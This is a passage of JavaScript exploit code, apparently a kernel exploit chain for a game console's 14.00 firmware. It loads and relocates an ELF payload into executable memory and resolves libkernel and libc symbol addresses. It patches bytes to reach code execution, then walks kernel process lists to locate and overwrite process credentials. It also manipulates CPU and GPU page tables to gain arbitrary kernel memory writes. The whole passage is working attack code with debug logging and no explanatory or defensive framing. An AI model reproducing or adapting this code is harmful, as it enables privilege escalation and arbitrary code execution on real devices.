                const poff = Number(p1410U64(elfBytes, ph + 0x08));
                const pvaddr = Number(p1410U64(elfBytes, ph + 0x10));
                const pfilesz = Number(p1410U64(elfBytes, ph + 0x20));
                const pmemsz = Number(p1410U64(elfBytes, ph + 0x28));
                if (ptype === 1) {
                  loads++;
                  if (poff + pfilesz > elfBytes.length || pvaddr + pmemsz > P1410_IMG_SIZE || pfilesz > pmemsz) { ok = false; break; }
                  img.set(elfBytes.subarray(poff, poff + pfilesz), pvaddr);
                  pFileszTotal += pfilesz;
                } else if (ptype === 2) {
                  dynOff = pvaddr; dynSize = pfilesz;
                }
              }
            }
            if (ok) {
              img[0x5f000] = 0xb8; img[0x5f001] = 0x41; img[0x5f002] = 0x41; img[0x5f003] = 0x41; img[0x5f004] = 0x41; img[0x5f005] = 0xc3;
            }
            let rela = 0, relaSz = 0, relaEnt = 24;
            let symtab = 0, strtab = 0, strsz = 0, syment = 24;
            let jmprel = 0, pltrelsz = 0, pltrel = 0;
            if (ok && dynOff >= 0) {
              for (let off = dynOff; off + 0x10 <= dynOff + dynSize; off += 0x10) {
                const tag = p1410U64(img, off), val = p1410U64(img, off + 8);
                if (tag === 0n) break;
                if (tag === 2n) pltrelsz = Number(val);
                else if (tag === 5n) strtab = Number(val);
                else if (tag === 6n) symtab = Number(val);
                else if (tag === 7n) rela = Number(val);
                else if (tag === 8n) relaSz = Number(val);
                else if (tag === 9n) relaEnt = Number(val);
                else if (tag === 0xan) strsz = Number(val);
                else if (tag === 0xbn) syment = Number(val);
                else if (tag === 0x14n) pltrel = Number(val);
                else if (tag === 0x17n) jmprel = Number(val);
              }
            }
            const targets = native_context.targets;
            const libkBase = Number(targets.errno_fn) - impl.lk_errno;
            const libcBase = Number(targets.libc_strerror) - 0x7b5a0;
            const symMap = {};
            const symKeys = Object.keys(P1410_SYMS);
            let resolved = 0, missing = '';
            for (let i = 0; i < symKeys.length; i++) {
              const n = symKeys[i];
              const ent = P1410_SYMS[n];
              symMap[n] = (ent[0] === 0 ? libkBase : libcBase) + ent[1];
              resolved++;
            }
            const baseAligned = ((libkBase & 0xfff) === 0) && ((libcBase & 0xfff) === 0) &&
              libkBase >= 0x800000000 && libkBase < 0x900000000 && libcBase >= 0x800000000 && libcBase < 0x900000000;
            const notifyMatch = Number(symMap['sceKernelSendNotificationRequest']) === Number(targets.notify_fn);
            const strerrorMatch = Number(symMap['strerror']) === Number(targets.libc_strerror);
            q.resKBase = libkBase; q.resCBase = libcBase;
            q.resAligned = baseAligned; q.resNotifyMatch = notifyMatch; q.resStrerrorMatch = strerrorMatch;
            q.resMode = 'nidtab'; q.resCount = resolved; q.resErr = missing;
            q.resOk = (missing === '' && resolved === 24 && baseAligned && notifyMatch && strerrorMatch);
            const readStr = (off) => {
              let out = '';
              for (let k = 0; k < 64 && off + k < img.length; k++) {
                const c = img[off + k];
                if (c === 0) break;
                out += String.fromCharCode(c);
              }
              return out;
            };
            let appliedRel = 0, appliedSym = 0, other = 0, unresolved = 0;
            const applyTable = (tbl, sz) => {
              if (!tbl || !sz || sz % 24 !== 0) { if (sz) other++; return; }
              const n = sz / 24;
              for (let i = 0; i < n; i++) {
                const b = tbl + i * 24;
                const ro = Number(p1410U64(img, b));
                const ri = p1410U64(img, b + 8);
                const ra = p1410U64(img, b + 16);
                const rtype = Number(ri & 0xffffffffn);
                const symidx = Number((ri >> 32n) & 0xffffffffn);
                if (ro + 8 > P1410_IMG_SIZE) { other++; continue; }
                if (rtype === 8) {
                  p1410PutU64(img, ro, BigInt.asUintN(64, BigInt(q.jxRxAddr) + ra));
                  appliedRel++;
                } else if (rtype === 1 || rtype === 6 || rtype === 7) {
                  if (!symtab || !strtab || !symidx || !syment) { unresolved++; continue; }
                  const symOff = symtab + symidx * syment;
                  if (symOff + 4 > P1410_IMG_SIZE) { unresolved++; continue; }
                  const nameOff = p1410U32(img, symOff) >>> 0;
                  const name = readStr(strtab + nameOff);
                  const addr = symMap[name];
                  if (((typeof addr === 'number' && Number.isSafeInteger(addr)) || typeof addr === 'bigint')) {
                    p1410PutU64(img, ro, rtype === 1 ? BigInt.asUintN(64, BigInt(addr) + ra) : BigInt(addr));
                    appliedSym++;
                  } else unresolved++;
                } else other++;
              }
            };
            if (ok) {
              applyTable(rela, relaSz);
              if (pltrel === 7) applyTable(jmprel, pltrelsz); else if (pltrelsz) other++;
            }
            ok = ok && loads === 3 && appliedRel === 140 && appliedSym === 24 && other === 0 && unresolved === 0;
            q.elfLoads = loads; q.elfRela = appliedRel; q.elfSym = appliedSym; q.elfUnresolved = unresolved; q.elfOther = other; q.elfPfilesz = pFileszTotal;
            q.elfOk = ok;
            q.jxEntry = ok ? (q.jxRxAddr + Number(entry)) : 0;
            if (ok) {
              // probe757: v0.28 outer already has native 14.00 kernel offsets and v0.27+ elfldr_spawn (breakat libkernel+15 then eboot main_offset 63), spawning socksrv in its own process.
              // Skip payload_terminate dlsym at 0x2f5 so payload_init returns to the probe after outer main injects bootstrap. (jmp 0x311 xor eax,eax; epilogue ret)
              img[0x2f5] = 0xe9; img[0x2f6] = 0x17; img[0x2f7] = 0x00; img[0x2f8] = 0x00; img[0x2f9] = 0x00;
              q.jxImg = img; q.jxOff = 0; q.jxChunksOk = 0;
              p1410StageBufs(q, 0);
              q.jxWrote = true;
              q.rbExp0 = BigInt.asUintN(64, BigInt(q.jxRxAddr) + 0x13732n);
              q.rbExp1 = 0x8000005fn; // fixed image constant at 0x13458 (0x13460 relocation is outside the 16-byte rbW0 block)
              q.rbExp2 = BigInt(symMap['malloc']);
              q.rbExp3 = BigInt(symMap['memcpy']);
            } else { q.jxImg = null; q.jxWrote = false; }
          } catch (e) { q.jxWrote = false; q.elfOk = false; q.jxEntry = 0; q.jxImg = null; }
          try {
            const rp = q.sPage;
            q.notifyPtr = rp;
            write_buffer(rp, new Uint8Array(0xc30));
            write32(rp + 0x10, 0xffffffff);
            write32(rp + 0x2c, 1);
            write_string(rp + 0x2d, 'FORGE ELF SYM HOME');
            write_string(rp + 0x42d, 'cxml://psnotification/tex_icon_system');
            q.notifyPrep = true;
          } catch (e) { q.notifyPrep = false; }
          try {
            const cp = q.drOut;
            q.ctxPtr = cp;
            write_buffer(cp, new Uint8Array(0x100));
            write64(cp + 0x00, P1410_MAGIC);
            write64(cp + 0x08, q.out1);
            write64(cp + 0x18, native_context.targets.syscall_wrapper);
            write64(cp + 0x20, 0);
            write64(cp + 0x28, q.notifyPtr);
            write64(cp + 0x30, q.pid);
            write64(cp + 0x48, 1000);
            write64(cp + 0x58, 500500);
            q.ctxPrep = true;
          } catch (e) { q.ctxPrep = false; }
          if (q.jxWrote && q.notifyPrep && q.ctxPrep && q.elfOk && q.resOk && q.jxTrunc === 0) q.jxStep = 'write'; else toVerify();
        } else toVerify();
        p1410Sync('P1410JX', `step=map|rx=0x${q.jxRxAddr.toString(16)}|rw=0x${q.jxRwAddr.toString(16)}|rxOk=${rxOk ? 1 : 0}|rwOk=${rwOk ? 1 : 0}|trunc=${q.jxTrunc}|wrote=${q.jxWrote ? 1 : 0}|img=0x${P1410_IMG_SIZE.toString(16)}|copyRounds=${P1410_COPY_ROUNDS}|src=${q.elfSrc}|len=${q.elfLen}|xfErr=${q.elfErr}|elfOk=${q.elfOk ? 1 : 0}|eType=${q.elfType}|eEntry=0x${q.elfEntry.toString(16)}|ePh=${q.elfPhnum}|loads=${q.elfLoads}|pFilesz=0x${q.elfPfilesz.toString(16)}|rela=${q.elfRela}|sym=${q.elfSym}|unres=${q.elfUnresolved}|other=${q.elfOther}|res=${q.resMode}|resOk=${q.resOk ? 1 : 0}|resCnt=${q.resCount}|resErr=${q.resErr}|al=${q.resAligned ? 1 : 0}|nm=${q.resNotifyMatch ? 1 : 0}|sm=${q.resStrerrorMatch ? 1 : 0}|libk=0x${q.resKBase.toString(16)}|libc=0x${q.resCBase.toString(16)}|nprep=${q.notifyPrep ? 1 : 0}|cprep=${q.ctxPrep ? 1 : 0}|ctx=0x${q.ctxPtr.toString(16)}|entry=0x${q.jxEntry.toString(16)}|err=${err}|next=${q.jxStep}|phase=${q.phase}`);
        return false;
      }
      if (q.jxStep === 'write') {
        const off = q.jxOff;
        const segOffs = [0, 0x4000, 0x8000, 0xa000];
        const lens = [0x4000, 0x4000, 0x2000, 0x2000];
        let ok = true, dbg = '';
        for (let i = 0; i < 4; i++) {
          const s1 = rv('jxS' + i), ww = rv('jxW' + i);
          if (s1 !== off + segOffs[i] || ww !== lens[i]) { ok = false; dbg += '|' + i + ':' + s1 + ',' + ww; }
        }
        if (ok) {
          q.jxChunksOk++;
          q.jxOff += P1410_STEP;
          if (q.jxOff < P1410_IMG_SIZE) p1410StageBufs(q, q.jxOff);
          else q.jxStep = 'final';
        } else toVerify();
        if (!ok || q.jxChunksOk <= 2 || q.jxChunksOk % 20 === 0 || q.jxStep === 'final') {
          p1410Sync('P1410JX', `step=write|rounds=${q.jxChunksOk}|off=0x${q.jxOff.toString(16)}|ok=${ok ? 1 : 0}${dbg}|want=${P1410_COPY_ROUNDS}|rw=0x${q.jxRwAddr.toString(16)}|err=${err}|next=${q.jxStep}|phase=${q.phase}`);
        }
        return false;
      }
      if (q.jxStep === 'final') {
        const s2 = rv('jxWSeekAll'), rr = rv('jxWRead');
        q.jxCopied = (s2 === 0 && rr === P1410_IMG_SIZE);
        if (q.jxCopied) q.jxStep = 'rbcheck'; else toVerify();
        p1410Sync('P1410JX', `step=final|seek=${s2}|r=${rr}|want=${P1410_IMG_SIZE}|ok=${q.jxCopied ? 1 : 0}|rounds=${q.jxChunksOk}|rw=0x${q.jxRwAddr.toString(16)}|err=${err}|next=${q.jxStep}|phase=${q.phase}`);
        return false;
      }
      if (q.jxStep === 'rbcheck') {
        const s0 = rv('rbS0'), w0 = rv('rbW0'), s1 = rv('rbS1'), w1 = rv('rbW1'), s2 = rv('rbS2'), rr = rv('rbR');
        const s3 = rv('rbS3'), rxWr = rv('rbXW'); q.rxWr = rxWr;
        const s4 = rv('rbS4'), w2 = rv('rbW2'), s5 = rv('rbS5'), r2 = rv('rbR2');
        let bssEnd = 0n; try { const rb2 = read_buffer(q.sPage + 0x20, 8); bssEnd = p1410U64(rb2, 0); } catch (e) {}
        q.bssEndOk = (s4 === 0 && w2 === 8 && s5 === 0 && r2 === 8 && bssEnd === BigInt.asUintN(64, BigInt(q.jxRxAddr) + 0x5c960n));
        let v0 = 0n, v1 = 0n, v2 = 0n, v3 = 0n, rb = null;
        try { rb = read_buffer(q.sPage, 0x20); } catch (e) {}
        if (rb && rb.length >= 0x20) { v0 = p1410U64(rb, 0); v1 = p1410U64(rb, 8); v2 = p1410U64(rb, 0x10); v3 = p1410U64(rb, 0x18); }
        q.jxImageOk = (s0 === 0 && w0 === 0x10 && s1 === 0x10 && w1 === 0x10 && s2 === 0 && rr === 0x20 && v0 === q.rbExp0 && v1 === q.rbExp1 && v2 === q.rbExp2 && v3 === q.rbExp3);
        if (q.jxImageOk) {
          q.stubAddr = q.jxRxAddr + 0x5f000;
          q.jxStep = 'stub';
        } else toVerify();
        p1410Sync('P1410JX', `step=rbcheck|io=${s0},${w0},${s1},${w1},${s2},${rr}|s3=${s3}|rxWr=${rxWr}|bssEnd=0x${bssEnd.toString(16)}|bssEndOk=${q.bssEndOk ? 1 : 0}|v0=0x${v0.toString(16)}|e0=0x${q.rbExp0.toString(16)}|v1=0x${v1.toString(16)}|e1=0x${q.rbExp1.toString(16)}|v2=0x${v2.toString(16)}|e2=0x${q.rbExp2.toString(16)}|v3=0x${v3.toString(16)}|e3=0x${q.rbExp3.toString(16)}|imageOk=${q.jxImageOk ? 1 : 0}|next=${q.jxStep}|phase=${q.phase}|err=${err}`);
        return false;
      }
      if (q.jxStep === 'stub') {
        const raw = v[q.ridx['stubCall']];
        const raw64 = (raw === null || raw === undefined) ? 0n : BigInt.asUintN(64, raw);
        const eax = rv('stubCall');
        q.stubRet = raw64; q.stubEax = eax;
        q.stubOk = (raw64 === 0x41414141n || eax === 0x41414141);
        if (q.stubOk) {
          write_buffer(q.sPage, new Uint8Array(0x300));
          const getpidPtr = BigInt.asUintN(64, BigInt(q.resKBase) + 0x1ba50n);
          write64(q.sPage + 0x00, getpidPtr);
          write64(q.sPage + 0x08, BigInt.asUintN(64, BigInt(q.sPage + 0x100)));
          write64(q.sPage + 0x10, BigInt.asUintN(64, BigInt(q.sPage + 0x120)));
          write64(q.sPage + 0x18, q.kpPipeFile);
          write64(q.sPage + 0x20, q.kpKdata);
          write64(q.sPage + 0x28, BigInt.asUintN(64, BigInt(q.sPage + 0x140)));
          write32(q.sPage + 0x100, q.kpPipe0 >>> 0); write32(q.sPage + 0x104, q.kpPipe1 >>> 0);
          write32(q.sPage + 0x120, q.kpMaster >>> 0); write32(q.sPage + 0x124, q.kpVictim >>> 0);
          write32(q.sPage + 0x140, 0);
          q.entryArg = q.sPage;
          q.jxStep = 'call';
        } else toVerify();
        p1410Sync('P1410JX', `step=stub|eax=0x${(eax >>> 0).toString(16)}|ret=0x${raw64.toString(16)}|stubOk=${q.stubOk ? 1 : 0}|rxWr=${q.rxWr}|imageOk=${q.jxImageOk ? 1 : 0}|kpM=${q.kpMaster}|kpV=${q.kpVictim}|kpP=${q.kpPipe0},${q.kpPipe1}|kpipe=0x${q.kpPipeFile.toString(16)}|kdata=0x${q.kpKdata.toString(16)}|next=${q.jxStep}|phase=${q.phase}|err=${err}`);
        return false;
      }
      if (q.jxStep === 'dlcall') {
        const raw = v[q.ridx['dlCall']];
        const raw64 = (raw === null || raw === undefined) ? 0n : BigInt.asUintN(64, raw);
        const eax = rv('dlCall');
        let outP = 0n;
        try { const b = read_memory(q.sPage + 0x148, 8, 'P1410DLOUT'); outP = p1410U64(b, 0); } catch (e) {}
        q.dlRaw = raw64; q.dlRet = eax; q.dlOut = outP;
        const libkHint = BigInt.asUintN(64, BigInt(q.resKBase) + 0x10b50n);
        q.dlOk = (eax === 0 && outP === libkHint);
        {
          // Pass real libkernel sceKernelDlsym as payload_args->sys_dynlib_dlsym; entry resolves its syscall thunk itself.
          const dlsymPtr = BigInt.asUintN(64, BigInt(q.resKBase) + 0x10b50n);
          write_buffer(q.sPage, new Uint8Array(0x200));
          write64(q.sPage + 0x00, dlsymPtr);
          write64(q.sPage + 0x08, q.sPage + 0x100);
          write64(q.sPage + 0x10, q.sPage + 0x120);
          write64(q.sPage + 0x18, 0);
          write64(q.sPage + 0x20, 0);
          write64(q.sPage + 0x28, q.sPage + 0x140);
          write32(q.sPage + 0x100, 0); write32(q.sPage + 0x104, 0);
          write32(q.sPage + 0x120, 0); write32(q.sPage + 0x124, 0);
          write32(q.sPage + 0x140, 0);
          q.entryArg = q.sPage;
          q.jxStep = 'call';
        }
        p1410Sync('P1410JX', `step=dlcall|eax=0x${(eax >>> 0).toString(16)}|raw=0x${raw64.toString(16)}|out=0x${outP.toString(16)}|hint=0x${libkHint.toString(16)}|dlOk=${q.dlOk ? 1 : 0}|next=${q.jxStep}|phase=${q.phase}|err=${err}`);
        return false;
      }
      if (q.jxStep === 'call') {
        const raw = v[q.ridx['jxCall']];
        const raw64 = (raw === null || raw === undefined) ? 0n : BigInt.asUintN(64, raw);
        const eax = rv('jxCall');
        q.jxEax = eax; q.jxRet = raw64; q.jxEntryCalled = true;
        let outU = 0;
        try { const b = read_memory(q.sPage + 0x140, 4, 'P1410OUT'); outU = p1410U32(b, 0) >>> 0; } catch (e) {}
        const outS = outU > 0x7fffffff ? outU - 0x100000000 : outU;
        q.entryOut = outS;
        q.jxEntryOk = (outU === 0);
        q.jxOk = q.jxImageOk && q.jxEntryOk;
        toVerify();
        p1410Sync('P1410JX', `step=entry|eax=0x${(eax >>> 0).toString(16)}|ret=0x${raw64.toString(16)}|outRaw=0x${outU.toString(16)}|out=${outS}|entryOk=${q.jxEntryOk ? 1 : 0}|imageOk=${q.jxImageOk ? 1 : 0}|CODEEXEC=${q.jxOk ? 1 : 0}|phase=${q.phase}|err=${err}`);
        return false;
      }
      toVerify();
      p1410Sync('P1410JX', `step=unknown:${q.jxStep}|phase=${q.phase}|err=${err}`);
      return false;
    }
    }
    if (ph === 'walk') {
      let b = null;
      try { b = read_memory(q.drOut, 16, 'P1410DYN'); } catch (e) {}
      const lo = b ? p1410U64(b, 0) : 0n, hi = b ? p1410U64(b, 8) : 0n;
      const h64 = (x) => '0x' + BigInt.asUintN(64, x).toString(16).padStart(16, '0');
      const canon = (x) => x >= 0xffff800000000000n && x <= 0xffffffffffffffffn;
      let step = q.walkStep;
      if (step === 'bucket') {
        q.curProc = lo; q.procTries = 0;
        if (canon(lo)) { q.walkStep = 'proc'; q.dynAddr = lo + 0xb8n; }
        else { q.phase = 'restore'; }
        p1410Sync('P1410W', `step=bucket|val=${h64(lo)}|phase=${q.phase}`);
      } else if (step === 'proc') {
        const pidRead = Number((lo >> 32n) & 0xffffffffn);
        const next = hi;
        q.procTries++;
        if (pidRead === q.pid) { q.walkStep = 'cred'; q.dynAddr = q.curProc + 0x40n; }
        else if (canon(next) && q.procTries < 12) { q.curProc = next; q.dynAddr = next + 0xb8n; }
        else { q.phase = 'restore'; }
        p1410Sync('P1410W', `step=proc|try=${q.procTries}|proc=${h64(q.curProc)}|pidRead=${pidRead}|next=${h64(next)}|stepNext=${q.walkStep}|phase=${q.phase}`);
      } else if (step === 'cred') {
        q.prevCred = q.cred; q.cred = lo;
        if (canon(lo)) { q.walkStep = 'vmspace'; q.dynAddr = q.curProc + 0x200n; q.phase = 'root2'; }
        else q.phase = 'restore';
        p1410Sync('P1410W', `step=cred|slot=proc+0x40|old=0x${q.prevCred.toString(16)}|new=0x${lo.toString(16)}|phase=${q.phase}`);
      } else if (step === 'vmspace') {
        q.vmspace = lo;
        if (canon(lo)) { q.pmap = BigInt.asUintN(64, lo + 0x2e8n); q.walkStep = 'pml4ptr'; q.dynAddr = BigInt.asUintN(64, q.pmap + 0x20n); } else q.phase = 'restore';
        p1410Sync('P1410W', `step=vmspace|proc=${h64(q.curProc)}|vm=${h64(lo)}|pmap=${h64(q.pmap)}|pml4ptrAddr=${h64(q.dynAddr)}|phase=${q.phase}`);
      } else if (step === 'pmap') {
        q.pmap = lo;
        if (canon(lo)) { q.walkStep = 'pml4ptr'; q.dynAddr = lo + 0x20n; } else q.phase = 'restore';
        p1410Sync('P1410W', `step=pmap|vm=${h64(q.vmspace)}|pmap=${h64(lo)}|phase=${q.phase}`);
      } else if (step === 'pml4ptr') {
        q.pml4 = lo;
        const S = q.walkVA;
        q.idx = { pml4: Number((S >> 39n) & 0x1ffn), pdpt: Number((S >> 30n) & 0x1ffn), pd: Number((S >> 21n) & 0x1ffn), pt: Number((S >> 12n) & 0x1ffn) };
        if (canon(lo)) { q.walkStep = 'pml4e'; q.dynAddr = lo + BigInt(q.idx.pml4 * 8); } else q.phase = 'restore';
        p1410Sync('P1410W', `step=pml4ptr|pmap=${h64(q.pmap)}|pml4=${h64(lo)}|idx=${q.idx.pml4},${q.idx.pdpt},${q.idx.pd},${q.idx.pt}|phase=${q.phase}`);
      } else if (step === 'pml4e') {
        q.pml4e = lo;
        const entry = lo;
        if ((entry & 1n) !== 0n) {
          const table = entry & 0x000ffffffffff000n;
          q.walkStep = 'pdpte'; q.dynAddr = BigInt.asUintN(64, q.dmapBase + table + BigInt(q.idx.pdpt * 8));
        } else q.phase = 'restore';
        p1410Sync('P1410W', `step=pml4e|val=${h64(lo)}|dyn=${h64(q.dynAddr)}|phase=${q.phase}`);
      } else if (step === 'pdpte') {
        q.pdpte = lo;
        const entry = lo;
        if ((entry & 1n) === 0n) { q.phase = 'restore'; }
        else if ((entry & 0x80n) !== 0n) {
          const phys = BigInt.asUintN(64, (entry & 0x000fffffc0000000n) | (q.walkVA & 0x3fffffffn));
          p1410RecordLeaf(q, entry, 1, q.dynAddr, phys);
        } else {
          const table = entry & 0x000ffffffffff000n;
          q.walkStep = 'pde'; q.dynAddr = BigInt.asUintN(64, q.dmapBase + table + BigInt(q.idx.pd * 8));
        }
        p1410Sync('P1410W', `step=pdpte|val=${h64(lo)}|ps=${(entry & 0x80n) ? 1 : 0}|phys=${h64(q.physByte)}|alias=${h64(q.dmapAlias)}|dyn=${h64(q.dynAddr)}|phase=${q.phase}`);
      } else if (step === 'pde') {
        q.pde = lo;
        const entry = lo;
        if ((entry & 1n) === 0n) { q.phase = 'restore'; }
        else if ((entry & 0x80n) !== 0n) {
          const phys = BigInt.asUintN(64, (entry & 0x000fffffffe00000n) | (q.walkVA & 0x1fffffn));
          p1410RecordLeaf(q, entry, 2, q.dynAddr, phys);
        } else {
          const table = entry & 0x000ffffffffff000n;
          q.walkStep = 'pte'; q.dynAddr = BigInt.asUintN(64, q.dmapBase + table + BigInt(q.idx.pt * 8));
        }
        p1410Sync('P1410W', `step=pde|val=${h64(lo)}|ps=${(entry & 0x80n) ? 1 : 0}|phys=${h64(q.physByte)}|alias=${h64(q.dmapAlias)}|dyn=${h64(q.dynAddr)}|phase=${q.phase}`);
      } else if (step === 'pte') {
        q.pte = lo;
        const entry = lo;
        if ((entry & 1n) !== 0n) {
          const phys = BigInt.asUintN(64, (entry & 0x000ffffffffff000n) | (q.walkVA & 0xfffn));
          p1410RecordLeaf(q, entry, 3, q.dynAddr, phys);
        } else q.phase = 'restore';
        p1410Sync('P1410W', `step=pte|val=${h64(lo)}|phys=${h64(q.physByte)}|alias=${h64(q.dmapAlias)}|phase=${q.phase}`);
      } else if (step === 'alias_check') {
        const ok = q.pageOk && lo === q.flagsPre[0] && hi === q.flagsPre[1];
        q.aliasOk = ok;
        if (ok) p1410StartWalk(q, 'alias', q.dmapAlias); else q.phase = 'restore';
        p1410Sync('P1410P', `alias=${h64(q.dmapAlias)}|phys=${h64(q.physByte)}|lo=${h64(lo)}|hi=${h64(hi)}|expLo=${h64(q.flagsPre[0])}|expHi=${h64(q.flagsPre[1])}|aliasOk=${ok ? 1 : 0}|phase=${q.phase}|next=${q.walkLabel}:${q.walkStep}`);
      } else {
        q.phase = 'restore';
        p1410Sync('P1410W', `step=unknown:${step}|phase=${q.phase}`);
      }
      return false;
    }
    if (ph === 'vmid_walk') {
      const err = p1410ReadErrno(v, q);
      let b = null;
      try { b = read_memory(q.drOut, 16, 'P1410VW'); } catch (e) {}
      const lo = b ? p1410U64(b, 0) : 0n, hi = b ? p1410U64(b, 8) : 0n;
      const h64 = (x) => '0x' + BigInt.asUintN(64, x).toString(16).padStart(16, '0');
      const isKptr = (x) => x >= 0xffff800000000000n && x <= 0xffffffffffffffffn;
      const goodPhys = (x) => x > 0n && x < 0x1000000000n;
      const step = q.vstep;
      if (step === 'vmid') {
        let vmid = -1;
        if (b) { const u = p1410U32(b, 0x0c); vmid = u > 0x7fffffff ? u - 0x100000000 : u; }
        q.vmid = vmid;
        if (vmid >= 1 && vmid <= 14) {
          q.vmidRec = BigInt.asUintN(64, 0xffffffff83dea570n + q.slide + BigInt(vmid) * 0x100n);
          q.vstep = 'rec'; q.dynAddr = BigInt.asUintN(64, q.vmidRec + 0x30n);
        } else { q.phase = 'remap_write'; }
        p1410Sync('P1410V1', `vmid=${vmid}|rec=${h64(q.vmidRec)}|step=${q.vstep}|phase=${q.phase}|err=${err}`);
      } else if (step === 'rec') {
        const root = hi;
        if (isKptr(root)) {
          q.vmidRoot = root;
          const idx39 = Number((BigInt(P1410_COPY) >> 39n) & 0x1ffn);
          q.dynAddr = BigInt.asUintN(64, root + BigInt(idx39 * 8));
          q.vstep = 'root';
        } else q.phase = 'remap_write';
        p1410Sync('P1410V2', `rec=${h64(q.vmidRec)}|paField=${h64(lo)}|root=${h64(root)}|step=${q.vstep}|phase=${q.phase}|err=${err}`);
      } else if (step === 'root') {
        q.vmRootEnt = lo;
        const phys = lo & 0x0000ffffffffffc0n;
        if ((lo & 1n) !== 0n && goodPhys(phys)) {
          const child = BigInt.asUintN(64, q.dmapBase + phys);
          const idx30 = Number((BigInt(P1410_COPY) >> 30n) & 0x1ffn);
          q.dynAddr = BigInt.asUintN(64, child + BigInt(idx30 * 8));
          q.vstep = 'pdp';
        } else q.phase = 'remap_write';
        p1410Sync('P1410V3', `rootEnt=${h64(lo)}|hi=${h64(hi)}|phys=${h64(phys)}|step=${q.vstep}|phase=${q.phase}|err=${err}`);
      } else if (step === 'pdp') {
        q.vmPdpEnt = lo;
        const phys = lo & 0x0000ffffffffffc0n;
        if ((lo & 1n) !== 0n && goodPhys(phys)) {
          const child = BigInt.asUintN(64, q.dmapBase + phys);
          const idx21 = Number((BigInt(P1410_COPY) >> 21n) & 0x1ffn);
          q.dynAddr = BigInt.asUintN(64, child + BigInt(idx21 * 8));
          q.vstep = 'pd';
        } else q.phase = 'remap_write';
        p1410Sync('P1410V4', `pdpEnt=${h64(lo)}|hi=${h64(hi)}|phys=${h64(phys)}|step=${q.vstep}|phase=${q.phase}|err=${err}`);
      } else if (step === 'pd') {
        q.vmPdEnt = lo;
        const phys = lo & 0x0000ffffffffffc0n;
        if ((lo & 1n) !== 0n && goodPhys(phys)) {
          const child = BigInt.asUintN(64, q.dmapBase + phys);
          const idx8k = Number((BigInt(P1410_COPY) >> 13n) & 0xffn);
          q.dynAddr = BigInt.asUintN(64, child + 0x800n + BigInt(idx8k * 8));
          q.vstep = 'leaf';
          p1410Sync('P1410V5', `pdEnt=${h64(lo)}|hi=${h64(hi)}|phys=${h64(phys)}|idx8k=${idx8k}|dyn=${h64(q.dynAddr)}|kind=8k|step=${q.vstep}|err=${err}`);
        } else {
          q.phase = 'remap_write';
          p1410Sync('P1410V5', `pdEnt=${h64(lo)}|hi=${h64(hi)}|phys=${h64(phys)}|kind=other|step=${q.vstep}|phase=${q.phase}|err=${err}`);
        }
      } else if (step === 'leaf') {
        const entry = lo;
        const pMask = 0xfffffff000n;
        const sPhys = q.pteSVal & pMask;
        const newLeaf = BigInt.asUintN(64, (entry & (0xffffffffffffffffn ^ pMask)) | sPhys);
        q.vmidLeafAddr = q.dynAddr; q.vmidLeafVal = entry; q.vmidNewLeaf = newLeaf;
        if ((entry & 1n) !== 0n && sPhys !== 0n) q.phase = 'vmid_patch'; else q.phase = 'remap_write';
        p1410Sync('P1410V6', `leafAddr=${h64(q.vmidLeafAddr)}|leaf=${h64(entry)}|hi=${h64(hi)}|sPhys=${h64(sPhys)}|newLeaf=${h64(newLeaf)}|step=${q.vstep}|phase=${q.phase}|err=${err}`);
      } else {
        q.phase = 'remap_write';
        p1410Sync('P1410VX', `step=unknown:${step}|phase=${q.phase}|err=${err}`);
      }
      return false;
    }
    if (ph === 'vmid_patch') {
      const err = p1410ReadErrno(v, q);
      const mr = rv('vpMap');
      q.vmidPatchRet = mr; q.gpuMapRet = mr;
      q.phase = (mr === 0 ? 'gpu_copy' : 'remap_write');
      const h64 = (x) => '0x' + BigInt.asUintN(64, x).toString(16).padStart(16, '0');
      p1410Sync('P1410VP', `leafAddr=${h64(q.vmidLeafAddr)}|leaf=${h64(q.vmidLeafVal)}|newLeaf=${h64(q.vmidNewLeaf)}|ret=${mr}|phase=${q.phase}|err=${err}`);
      return false;
    }
    if (ph === 'gpu_setpte') {
      const err = p1410ReadErrno(v, q);
      const mr = rv('gsMap');
      q.gpuMapRet = mr;
      q.phase = (mr === 0 ? 'gpu_copy' : 'remap_write');
      const h64 = (x) => '0x' + BigInt.asUintN(64, x).toString(16).padStart(16, '0');
      p1410Sync('P1410GS', `copyPTEAddr=${h64(q.copyPTEAddr)}|copyLeaf=${h64(q.copyLeafVal)}|newPteGpu=${h64(q.newPteGpu)}|mapRet=${mr}|phase=${q.phase}|err=${err}`);
      return false;
    }
    if (ph === 'gpu_copy') {
      const err = p1410ReadErrno(v, q);
      let post = [];
      try {
        const b = read_memory(q.drOut, 32, 'P1410POST');
        post.push(p1410U64(b, 0), p1410U64(b, 8), p1410U64(b, 16), p1410U64(b, 24));
      } catch (e) { post = [0n, 0n, 0n, 0n]; }
      q.flagsPost = post;
      const match = (q.flagsNew.length === 4 && post[0] === q.flagsNew[0] && post[1] === q.flagsNew[1] && post[2] === q.flagsNew[2] && post[3] === q.flagsNew[3]);
      const restRet = rv('gcRest'), xw = rv('gcXW'), xr = rv('gcXR'), cw = rv('gcCmdW'), cr = rv('gcCmdR'), sub = rv('gcSubmit'), slp = rv('gcSleep');
      q.gpuDirectOk = !!match;
      q.writeRet = (q.gpuMapRet === 0 && restRet === 0 && xw === 0x1000 && xr === 0x1000) ? [0, 0, 0, 0] : [q.gpuMapRet, restRet, xw, xr];
      const jitEligible = (q.rootOk && q.curProc !== 0n && q.curProc >= 0xffff800000000000n && q.hitFd >= 0 && q.twentyTwo && !q.jitDone);
      q.phase = match ? (jitEligible ? 'jit_cred' : 'verify') : 'remap_write';
      const h64 = (x) => '0x' + BigInt.asUintN(64, x).toString(16).padStart(16, '0');
      p1410Sync('P1410G2', `ret=${q.gpuMapRet},${restRet},${xw},${xr},${cw},${cr},${sub},${slp}|postSf=${h64(post[0])}|postT=${h64(post[1])}|postQa=${h64(post[2])}|postUt=${h64(post[3])}|newSf=${h64(q.flagsNew[0])}|newT=${h64(q.flagsNew[1])}|newQa=${h64(q.flagsNew[2])}|newUt=${h64(q.flagsNew[3])}|match=${match ? 1 : 0}|phase=${q.phase}|err=${err}`);
      return false;
    }
    if (ph === 'remap_read') {
      const err = p1410ReadErrno(v, q);
      const mapRet = rv('raMap'), restRet = rv('raRest'), mp1 = rv('raMp1'), mp2 = rv('raMp2');
      const xw = rv('raXW'), yr = rv('raYRd');
      let b = null;
      try { b = read_buffer(q.sPage, 0x1000); } catch (e) {}
      let sf = 0n, t = 0n, qa = 0n, ut = 0n;
      if (b && b.length >= 0x1000) {
